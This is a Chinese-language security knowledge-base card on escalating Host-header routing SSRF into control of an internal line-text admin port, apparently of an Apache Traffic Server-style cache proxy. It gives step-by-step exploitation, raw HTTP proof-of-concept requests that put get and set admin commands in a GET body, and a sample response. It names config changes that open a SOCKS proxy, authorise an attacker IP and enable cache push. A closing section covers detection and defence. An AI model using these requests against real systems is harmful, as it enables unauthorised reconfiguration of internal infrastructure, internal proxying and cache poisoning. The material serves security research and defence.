---
id: web-generic-ssrf-host-routing-line-protocol-admin-content-length-command-injection
title: 错误 Host 路由到内网行文本管理端口：GET 带 Content-Length 请求体把一行管理命令喂给 ATS Overseer 类管理口，get/set 改配置开 SOCKS 代理
type: scenario
domain: web
path: web/generic/ssrf
technique: host-routing-line-protocol-admin-content-length-command-injection
tags:
- web
- ssrf
- host-header
- reverse-proxy
- load-balancer
- routing
- admin-port
- text-protocol
- content-length
- command-injection
- ats
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1512
  verified_at: '2026-12-22T07:14:40+08:00'
  notes: 已对照原文核对：Host 指向 8082 管理端口的逐行文本回显（Ok/Unknown Command/is unavailable）、HELP 列命令集、GET+Content-Length 请求体单行 get proxy.config.alarm_email 回显、以及经 set 开 SOCKS/授权 IP/HTTP push 的描述均与原文一致；原文未贴 set 完整报文，卡片已注明示意；原文未给版本、无 CVE；域名为占位符，已去除工具名表述。
url: /docs/web/generic/ssrf/web-generic-ssrf-host-routing-line-protocol-admin-content-length-command-injection/
draft: false
kb_aliases:
- Host 路由打 Overseer 管理口
- 行文本管理协议 SSRF 命令注入
- GET Content-Length body 命令
- 缓存代理管理端口 SSRF
- Host routing admin protocol
- Traffic Server Overseer SSRF
- 逐行命令协议 SSRF
---

## 一句话结论

当负载均衡/反向代理按未校验的 `Host` 头把请求转发到内网时，把 `Host` 设为内网 IP 的缓存代理管理端口（如 ATS Traffic Server 的 Overseer 管理口 8082），请求字节会被逐行当作该行文本协议的命令；在 `GET` 请求里加 `Content-Length` 并把一行管理命令（`get <var>` / `set <var> = "<value>"`）放进请求体，就能读配置、改配置（开启 SOCKS 代理、给攻击者 IP 授权、开启 HTTP push 推缓存），把路由型 SSRF 升级为管理面控制。

## 原理

- **错误 Host 路由**：前端按 `Host` 头选择上游并把原始请求转发过去；`Host` 填 `<internal-ip>:<port>` 时，请求被送到内网主机该端口。若目标是管理端口而非业务 HTTP，攻击者就能直接对它说话。
- **行文本协议（Overseer）**：该管理口把收到的每个换行当作一条命令，`help` 会返回命令集：`get <variable-list>`、`set <variable-name> = "<value>"`、`help`、`exit`，变量名来自 `conf/yts/stats` 记录。正常 HTTP 请求的请求行与各个头部行会被当成一行行命令去解析：不认识的回 `Unknown Command`，其它行（如 `/ HTTP/1.1 is unavailable`）被当作参数错误，因此响应体里会出现大量 `Ok`/`Unknown Command` 交错文本——这既是识别特征，也解释了为什么普通请求「打不干净」。
- **为什么能注入**：`get`/`set` 命令需要独立的一行，HTTP 请求头里塞进去的命令行往往带 `:` 或 HTTP 语法而解析失败。HTTP 允许 `GET` 带请求体（只要写 `Content-Length`），把 `get proxy.config.alarm_email` 这样的纯命令作为 body 发出去，管理口读到 body 那一行时就是一条完整命令，能正常执行并回显。
- **控制面效果**：`set` 可改任意记录：开启 socks processor 对应的 SOCKS 代理端口、把攻击者 IP 加进管理/访问 ACL、开启 `proxy.config.http.push_method_enabled` 一类 HTTP push 开关把内容直接推进缓存等——由 SSRF 变成内网代理、缓存投毒乃至持久控制。
- **边界**：目标管理口必须从反代所在网络位置可达（很多管理口只配了「内网可达」）；管理口若要求认证或只绑 127.0.0.1/带 TLS，则这条链不成立。响应会夹带大量 `Unknown Command` 噪声，但命令回显（变量值、`Ok`）可直接看到。

## 触发条件

- 反向代理/负载均衡按可控 `Host` 路由，且不校验目标地址（可填内网 IP 与端口）。
- 内网存在行文本管理协议的端口（缓存代理、代理/LB 的管理口），且从反代网络位置可达。
- 管理口对未知 HTTP 语法行只回 `Unknown Command` 而不重置连接。
- 攻击者能发带 `Content-Length` 与非空 body 的 `GET` 请求（手动重放/代理工具、nc 或自写 socket 均可）。

## 利用步骤

1. 先用唯一子域确认 Host 路由 SSRF（`Host: <uniq>.<collab-domain>` 收到回连），再把 `Host` 改为内网 IP 用 Intruder 扫端口/看响应长度差异。
2. 命中候选管理口时，发 `GET /` + `Host: <internal-ip>:<port>`：若响应出现 `Ok`、`Unknown Command`、`/ HTTP/1.1 is unavailable` 这类逐行文本回显，说明是行文本协议。
3. 用请求行当命令探测：`HELP / HTTP/1.1` + `Host: <internal-ip>:<port>`，读到 `commands:` 列表（get/set/help/exit）与协议名，确认解析器行为。
4. 用 `GET` + `Content-Length` + body 里的单行命令读配置：body 写 `get proxy.config.alarm_email`（长度用 Content-Length 精确给出，行尾按需带 CRLF）；从回显读出变量值。
5. 用 `set <var> = "<value>"` 改配置：如开 SOCKS processor、设置 ACL 允许自己的 IP、开启 HTTP push；每改一项都用 `get` 或实际连接验证。
6. 借助生效的 SOCKS/缓存/代理能力访问内网、推入内容或进一步控制。

## PoC

```http
GET / HTTP/1.1
Host: <internal-ip>:8082
Connection: close
```

```http
HELP / HTTP/1.1
Host: <internal-ip>:8082
```

```http
GET / HTTP/1.1
Host: <internal-ip>:8082
Content-Length: 34

GET proxy.config.alarm_email
```

响应（节选，逐行回显）：

```text
HTTP/1.1 200 Connection Established
Transfer-Encoding: chunked
Connection: keep-alive

Ok
/ HTTP/1.1 is unavailable
Ok
Unknown Command
Ok
proxy.config.alarm_email = "<configured value>"
```

改动配置的命令同理：

```http
GET / HTTP/1.1
Host: <internal-ip>:8082
Content-Length: <len>

SET proxy.config.alarm_email = "attacker@example.tld"
```

（原文未贴出每个 `set` 的完整报文，仅说明通过 `set` 开启 SOCKS 代理、授予自身 IP 权限、开启 HTTP push 等；本卡按同一 `get` 报文的 body 行格式给出示意，`set` 是否需大写按目标解析器实测。）

## 变体与关联

- 变体：管理口若接受 chunked，可去掉 `Content-Length` 用分块发送 body 行；也可把命令放进请求行/头部配合 `Content-Length` 等头语法。
- 变体：同一思路适用于任何「Host 路由可达的内网行文本协议」（缓存/LB 管理口、健康检查/TCP 端口、Redis/电文协议等），只要协议的命令行能落在 body 或可绕开的行里。
- 变体：管理口常见端口可预先用扫描 + 文本回显特征（`Ok`/`Unknown Command`/`is unavailable`）指纹化。
- 关联：[[web-generic-ssrf-host-header-routing-ssrf]]（Host 路由 SSRF 基础）、[[web-generic-ssrf-cracking-the-lens-hidden-header-request-line-probe]]（同一研究里的盲探测方法）、[[web-generic-ssrf-host-header-userinfo-at-waf-routing-bypass]]、[[web-generic-ssrf-host-value-path-normalization-wildcard-loopback-ssrf]]、[[web-generic-ssrf-cache-prefetch-absolute-img-url-xss-to-ssrf]]（同文的其它错误路由/辅助系统攻击）。
- 边界：请求行/头部不是合法命令会被继续回 `Unknown Command`；如果管理口对 HTTP 语法直接断开或加认证，则改用其它命令注入载体或放弃。

## 检测与防御

- 反向代理/负载均衡不要按客户端可控的 `Host` 直接决定上游；用固定映射/allowlist，拒绝内网 IP 与非常规端口的 Host。
- 管理端口与业务前端网络隔离：只监听管理网/127.0.0.1，ACL 只放行运维跳板；不要与公网反代处于同一可达网段。
- 给管理口加认证/TLS，关闭不必要的 HTTP push、SOCKS processor 等能力。
- 监控：`Host` 为内网 IP/非常规端口；`GET` 请求带 body 且 body 为 `get`/`set`/`help` 等行文本命令；响应出现 `Unknown Command`/`is unavailable` 等回显；管理口出现异常来源的连接。
